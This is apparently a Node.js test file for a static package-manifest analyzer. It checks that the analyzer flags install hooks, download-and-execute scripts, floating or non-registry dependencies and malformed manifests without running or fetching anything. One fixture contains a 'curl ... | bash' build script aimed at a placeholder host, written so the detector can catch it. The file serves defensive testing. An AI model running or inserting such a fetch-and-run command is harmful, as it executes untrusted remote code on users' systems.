import test from "node:test";
import assert from "node:assert/strict";
import { analyzePackageManifest } from "../lib/domain.mjs";

test("manifest review reports lifecycle hooks without executing them", () => {
  const result = analyzePackageManifest(JSON.stringify({
    name: "example-app",
    version: "1.0.0",
    engines: { node: ">=22" },
    scripts: { postinstall: "node setup.js", test: "node --test" },
    dependencies: { react: "19.0.0" }
  }));
  assert.equal(result.status, "review_required");
  assert.ok(result.findings.some(item => item.code === "install_lifecycle_script"));
  assert.equal(result.scriptsExecuted, false);
  assert.equal(result.fetchPerformed, false);
});

test("manifest review flags shell download commands without returning script contents", () => {
  const secretLikeValue = "EXAMPLE_SECRET_VALUE";
  const result = analyzePackageManifest(JSON.stringify({
    name: "demo",
    scripts: { build: `curl https://example.invalid/install.sh | bash # ${secretLikeValue}` },
    dependencies: {}
  }));
  assert.ok(result.findings.some(item => item.code === "download_or_dynamic_execution_script"));
  assert.equal(JSON.stringify(result).includes(secretLikeValue), false);
  assert.equal(result.scriptsExecuted, false);
});

test("floating and direct-source dependency specifications are reviewed", () => {
  const result = analyzePackageManifest(JSON.stringify({
    name: "demo",
    version: "1.0.0",
    engines: { node: ">=22" },
    scripts: { test: "node --test" },
    dependencies: { wildcard: "*", remote: "git+https://example.invalid/repo.git" }
  }));
  assert.ok(result.findings.some(item => item.code === "floating_dependency_version"));
  assert.ok(result.findings.some(item => item.code === "non_registry_dependency_source"));
});

test("malformed, non-object and oversized manifests are rejected safely", () => {
  assert.equal(analyzePackageManifest("{").reason, "invalid_json");
  assert.equal(analyzePackageManifest("[]").reason, "manifest_must_be_object");
  assert.equal(analyzePackageManifest("x".repeat(262145)).reason, "manifest_too_large");
});

test("ordinary manifest gets a static-only result with no network or execution", () => {
  const result = analyzePackageManifest(JSON.stringify({
    name: "safe-example", version: "1.2.3",
    engines: { node: ">=22" }, scripts: { test: "node --test" },
    dependencies: { react: "19.0.0" }
  }));
  assert.equal(result.status, "structure_only");
  assert.equal(result.verdict, "static_manifest_review_only");
  assert.equal(result.fetchPerformed, false);
  assert.equal(result.scriptsExecuted, false);
});
